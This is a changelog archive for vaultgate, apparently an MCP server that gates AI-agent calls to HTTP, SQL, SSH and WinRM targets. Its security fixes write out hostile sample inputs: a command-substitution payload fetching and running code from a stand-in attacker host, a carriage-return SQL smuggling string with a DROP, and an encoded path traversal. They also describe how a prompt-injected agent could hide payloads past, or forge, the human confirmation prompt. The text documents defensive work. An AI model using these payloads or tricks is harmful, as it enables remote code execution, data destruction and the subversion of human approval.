# Changelog archive (2)

Earlier entries from [`../CHANGELOG.md`](../CHANGELOG.md), kept verbatim. This file holds
0.1.0-rc.10; [`changelog-archive.md`](changelog-archive.md) holds 0.1.0-rc.1 to 0.1.0-rc.9.
Each archive stays inside the repository's 64 KiB file gate.

## [0.1.0-rc.10] - 2026-09-24

### Added

- A confirmation-message rendering test per connector (spec 13 §13.8, M14; ACT-43): the exact
  ACT-42 message for an `http` POST, a `sql_execute` statement, an `ssh_run` command and a
  `winrm_run` command, each asserted whole and asserted to contain no policy pattern (every
  target in the test carries one no call matches), no vault item id and no injected value. The
  vault is made to refuse everything first, so a message that survives proves the credential was
  never fetched (ACT-41). A statement longer than 1 KiB is cut at the first KiB, and `sql_query`
  — a read whatever the policy says — is never confirmed at all.
- `connectLegacySdkClient` in the test support: the real MCP client SDK on the 2025 wire, used by
  the ACT-76 cases below.

### Changed

- The changelog keeps the recent releases; 0.1.0-rc.1 to 0.1.0-rc.5 moved verbatim to
  `docs/changelog-archive.md`. The file had reached five bytes below the repository's 64 KiB
  file-size gate, so the next entry of any size would have failed the gate for whoever wrote it.
- **Spec ACT-48 is rewritten: there is no in-band elicitation fallback for the older protocol
  wire, and there cannot be one in this deployment model.** The clause previously required the
  engine to fall back to the SDK's server-to-client `elicitation/create` request when the
  negotiated revision predates the multi-round-trip pattern but the client declared `elicitation`
  at initialisation. Implementing it proved impossible under MCP-1's stateless handler, which
  builds a fresh server per HTTP request and so never sees `initialize` — the one place the older
  wire has to declare that capability. The SDK documents the same boundary on its per-request
  capability view ("per-request instances that never saw an initialize (stateless legacy) hold
  nothing, so gates refuse there"), and its legacy shim, asked to fulfil the request anyway,
  answers "no client capabilities are available on this connection — per-request legacy serving
  cannot receive server-to-client requests". Attempting the fallback is strictly worse than
  refusing: measured against a real SDK client on `2025-11-25`, it returns an untyped `isError`
  text result in place of the `confirmation_unavailable` code an agent can act on, writes no
  `action_calls` row at all, and still shows no human a prompt. The `confirmation_unavailable`
  refusal therefore stands, ACT-48 and ACT-76 now say why, `docs/PLAN.md`'s M14 entry is
  corrected, and the operator guides tell an operator what to do instead (a client on
  `2026-07-28`, or `confirm_writes: false` with the ACT-63 review). Two tests drive a real SDK
  client on the older wire and pin what it actually gets: the refusal, no prompt shown though the
  client offered to render one, the ACT-60 row written — and a read on the same target and the
  same wire still served, so the limit is the confirmation and nothing else.
- `docs/spec/12-compatibility.md` gains §12.2.1, a form-mode elicitation row per client. Only
  `@modelcontextprotocol/client` is marked supported, evidenced by the in-process suite that runs
  in CI; every product client is "not yet verified" rather than guessed, and the section says a
  row is filled in only from a run someone performed and recorded.

- Policy-form validation messages, the call-history and unexpected-write views, and grant
  management from the connected-clients list (spec 13 §13.3.2 and §13.12, M14; ACT-5, ACT-6,
  ACT-7, ACT-49, ACT-63). A target's page gains **The whole call history**, which pages back
  through its `action_calls` rows 50 at a time, newest first, on a keyset cursor so a page never
  shifts while rows are appended or retired. The Actions section gains **Unexpected writes**
  (`/account/actions/unexpected`): every call across every target that was not a read and whose
  elicitation did not end in an accepted confirmation, with the target, the client, the tool, the
  classification, the outcome and an excerpt of the stored — already scrubbed — arguments, so a
  target with `confirm_writes: false` is reviewable and a declined, cancelled, expired or refused
  confirmation on any other target is visible. Rows left behind by a deleted target keep its name
  without a link (ACT-8). A rejected save now shows each problem against the control it names,
  with an operator-facing sentence per policy field of every connector and the check's own detail
  in brackets; a problem that names no control — the destination as a whole, the vault item's
  fields — is still listed under the banner, so nothing is hidden. The account page's
  connected-clients list gains a **Targets** column with a Remove form per grant and a picker for
  the rest, injected by the composition layer so `src/oauth/` still knows nothing of the actions
  layer (ACT-70); it writes through the same service, the same ID-15 gate and the same ACT-7
  audit events as the target's own page. `confirm_writes` was already on by default in the form;
  a target that allows a non-read operation and has it turned off now carries a standing note
  saying what that means, which needed each connector to answer whether its policy allows
  anything but a read.
- `npm run check:requirements` (`scripts/check-requirement-citations.mjs`), part of
  `npm run quality`: every `ACT-n` the specification defines must be named by at least one test
  title. The `browser` requirements of M15 (ACT-29…33, ACT-91…102) are allowlisted inside the
  script with their reason; every other actions requirement is cited, and the gate fails if one
  loses its citation or if an allowlisted identifier leaves the specification.

- `winrm` connector runtime and `winrm_run` (spec 14 §14.6 and spec 13 §13.6.5, M13; ACT-27,
  ACT-28, ACT-89, ACT-90): the tool is listed on a deployment with `VAULTGATE_ENABLE_ACTIONS=true`
  and `VAULTGATE_ACTIONS_ENABLE_WINRM=true` for tokens holding `actions:winrm`. A `winrm` target
  names the WS-Management endpoint (`https://host:5986/wsman`; a plain `http://` one only on an
  `internal` target, which the save-time check insists on), the login name the command runs as,
  the shell (`powershell` by default, or `cmd`) and optionally the SHA-256 of the listener's leaf
  certificate. That pin replaces the system certificate store rather than adding to it, which is
  what a listener with its own certificate needs: the socket is held corked until the certificate
  presented matches, so nothing — least of all the credential — is sent to a host that fails the
  check, and a mismatch is `tls_error`. The credential is a password from the vault item, sent as
  `Basic` over TLS. The policy names either a list of command patterns or `any_command`, exactly
  as `ssh`. The WS-Management client is written here rather than taken from npm — the M13 spike
  compared the published clients against it and is recorded under M13 in `docs/PLAN.md` — so the
  connector adds no dependency: six SOAP exchanges (`Create` the shell, `Command`, `Send` for
  standard input, `Receive` polled until the command state is `Done`, `Signal terminate`,
  `Delete`) over the pinned transport, and a reader written for exactly the elements those
  responses carry, which refuses a DOCTYPE, an entity of any kind, a comment, a CDATA section, an
  over-deep or over-wide document and a stream that is not base64. A PowerShell command is sent as
  an `-EncodedCommand` with `WINRS_SKIP_CMD_SHELL`, so nothing re-parses the quoting the agent
  wrote; a `cmd` command is the command line `cmd.exe` parses. The policy timeout signals
  `terminate` and then deletes the shell, both on a short deadline of their own. Contract tests
  drive the connector against a fake WS-Management destination that scripts all six operations,
  asserts the exact `Command`, `Send` and `Signal` envelopes, polls slowly, faults, answers 401
  and a body that cannot be read, and echoes the password back for the canary suite. A JavaScript
  fault escaping the connector is `connector_fault`, never `upstream_error`. Operator
  guide: `docs/guides/actions.md` ("Creating a `winrm` target", "Calling a `winrm` target"); tool
  reference: `docs/guides/tools-and-scopes.md`.
- The account page can create and edit `winrm` targets, with the same standing warning on a
  target that allows any command (ACT-88).
- The pinned HTTPS transport can pin a destination to its leaf certificate
  (`src/net/certificate-pin.ts`, ACT-57). Only a caller that supplies a certificate check gets the
  behaviour; the CIMD fetcher and the `http` connector are unchanged and keep verifying against
  the system store.
- ACT-57, T33: the certificate guard treats a peer that presented no certificate as a failed
  pin rather than asking for the digest of nothing, which would have thrown inside the socket's
  own event listener, an uncaught exception rather than a failed call. The socket was already
  left corked, so no credential could have reached such a peer either way.

### Fixed

- **ACT-35, ACT-39, ACT-88: a wildcard in a command allowlist was an unrestricted shell.** `*`
  matches any run of characters, and `;`, `&&`, `|`, a backtick and `$( )` are characters, so a
  pattern could not restrain them: measured against the operator guide's own recommended
  patterns, `journalctl -u nginx --since *` admitted
  `journalctl -u nginx --since $(curl -s http://attacker/p | sh)`, and bounding the wildcard on
  both sides — the shape the guide presented as the safe idiom — did not help, because command
  substitution sits inside the run the `*` matches. Every `allowed_commands` target holding a
  wildcard was therefore an `any_command` target in practice, but without the deployment switch,
  the standing operator warning, `unrestricted: true` in `actions_list_targets` or the full
  command in `classification` — the whole of T24's command-allowlist mitigation, bypassed by
  punctuation. A command on a target that is not an any-command one may now contain no shell
  metacharacter (`;`, `&`, `|`, a backtick, `$`, `<`, `>`, `(`, `)`), exactly as it may contain
  no line break, and is refused with the new `policy_denied` reason `command_metacharacter`
  before anything connects. A pattern that holds one is refused at save, because no command that
  matched it could ever be allowed. The refusal is a runtime rule rather than a save-time
  warning because a warning would have had to fire on every wildcard, which is most of them: a
  wildcard is a legitimate way to fill in an argument, and it is now only that. The guide says
  what a `*` can and cannot do, including the residue a wildcard genuinely leaves — the rest of
  the allowed program's own command line, which needs no metacharacter — and the specification
  says what the code does.
- **ACT-42, ACT-43: the human confirmation prompt was silently truncated, and its trailer could
  be forged.** The prompt is what T24 relies on to stop a prompt-injected agent in front of an
  honest human, and a person who ticks a box for text whose dangerous clause was cut has been
  given the appearance of consent rather than the substance: a 1210-character command showed
  1024 characters with the tail invisible and nothing saying so. The summary is now the first
  768 characters and the last 192 — the tail is where an appended payload hides — and the
  message carries a line of vaultgate's own saying how many characters are missing and the
  SHA-256 of the whole operation. vaultgate does not refuse to confirm a long operation: refusing
  would push an operator towards `confirm_writes: false`, which is the weaker of the two states
  the clause exists to protect. Every line of the summary is now quoted with `>` and the message
  says so, so an agent can no longer reproduce the prompt's own trailer between the `\n\n`
  delimiters and make the message appear to end early — anything it wrote is a quoted line, and
  the trailer is the only unquoted one. On the audit side, an `arguments` value cut at the 4 KiB
  cap now says so in the stored text and carries the SHA-256 of the whole: `ssh` and `winrm` have
  ACT-88's full command in `classification`, but a 64 KiB `sql` statement had no fallback at all
  and hid its operative clause from the ACT-63 unexpected-write view.
- **ID-18: a synchroniser token of the same code-unit length but a different byte length crashed
  the route.** `timingSafeEqual` raises a `RangeError` on buffers of different lengths, so the
  comparison threw and the route answered `500` with no audit event, where ID-18 requires `403`
  with one — a silent gap in the trail is exactly what an operator needs to see. The comparison
  is over byte lengths now.
- **ID-24: a notice query parameter naming an inherited property crashed the page.** `/account`
  and `/account/actions/:id` indexed a plain object with the parameter, so `?notice=constructor`
  returned a function to the renderer and answered `500`. The lookup is an own-property one.
- **ID-19: the Actions pages inherited their CSP and `no-store` from identity's mount order.** The
  headers arrived only because `identity.routes` is mounted before the actions pages in
  `http/app.ts`. The pages now set them through the middleware identity hands the composition
  layer, and a test asserts both on every Actions page.
- **ACT-53: a driver message reached the log unscrubbed on one path in `sql` and `winrm`.** pino's
  OPS-1 redaction works by field name, so the free-text reason logged when a session would not
  close or a shell would not delete was the one place upstream text left those connectors without
  passing the call's scrub table. `RunSupport` gains `scrub`, which both now use. The `winrm`
  half also logged only the fixed §13.16 sentence rather than the service's own words, so it said
  nothing an operator could act on; it now reports the fault's reason, scrubbed.
- Performance, not a defect: `engine-run` scrubbed every captured stream twice, once in the
  capture pass and again in the deep pass over the merged result — about 166 ms per MiB with a
  four-secret table, on the event loop that also serves OAuth and the operator pages. Only the
  connector's own result fields go through the deep pass now, and the scrubber skips a position
  no variant can begin at, which is nearly all of them.
- **ACT-51, ACT-52, ACT-53: a body that was not text defeated the scrubber.** The `http`
  connector base64-encoded the body itself; base64 is positional, so no ACT-51 variant matched
  and the credential came back verbatim under `body_encoding`, at any offset. Connectors no
  longer encode: `Scrubber` gains `bytes` and `base64`, `ConnectorOutput` a `base64` list, and
  the engine scrubs raw bytes before it encodes and cuts. `sql`'s binary columns are closed the
  same way and `Scrubber.buffer` scrubs bytes too. Every connector with a body has a non-textual
  canary test, against an `http` fake that can now answer arbitrary bytes under a chosen type.
- **ACT-36: a bare carriage return smuggled a second statement past the SQL classifier.** A `--`
  comment ends at a bare CR on both engines but ran to `\n` here, so `SELECT 1 --x\r; DROP t`
  classified `read`. It now ends at either terminator, and ACT-34's command `*` stops at CR too,
  so an allowlist pattern cannot span a line the server splits. A `statement` may
  no longer carry a NUL or other C0 control character but tab, CR and LF, as ACT-27 requires of a
  `command` (ACT-23), and `DBCC`, `WRITETEXT`, `UPDATETEXT` and `READTEXT` join ACT-37's deny
  set, an omission corrected in both places.
- **ACT-51: the `winrm` `Basic` pair was never scrubbed.** Its login name is in the
  destination, so the engine built the scrub table without one and never made the
  `base64(username:password)` variant it sends; a listener echoing that header back in a fault
  leaked the pair. `ConnectorSchemas` gains `basicUsername`.
- **ACT-20, ACT-35: `%2F` in a path walked past `allowed_paths`.** Normalisation decodes
  unreserved characters only, so `/orders/..%2F..%2Fadmin%2Fusers` matched `/orders/*` and
  reached the wire unchanged. Both are now refused in the path, not the query.
- ACT-88: a target submission naming a deployment-gated policy field is now refused and told why,
  instead of being dropped in silence. The account page does not draw the any-command field where
  `VAULTGATE_ACTIONS_ALLOW_ANY_COMMAND` is off, so an ordinary browser never sends one; a
  hand-made request that did was saved as an ordinary restricted target, and the same request with
  an empty command allowlist was answered "give at least one command pattern, or set any_command",
  advising the operator to do the very thing the deployment forbids. The switch could never be
  defeated, so this was an honesty defect rather than a security one, but the service's own
  refusal was unreachable on the only path that writes a target. Found by the M12 live test.

## Earlier releases

Release candidates 0.1.0-rc.1 to 0.1.0-rc.9 are in
[`docs/changelog-archive.md`](docs/changelog-archive.md). They are kept verbatim; this file holds
the current release and the ones after it, so it stays inside the repository's 64 KiB file gate.

[0.1.0-rc.10]: https://github.com/adamrowles1996/vaultgate/compare/v0.1.0-rc.9...v0.1.0-rc.10
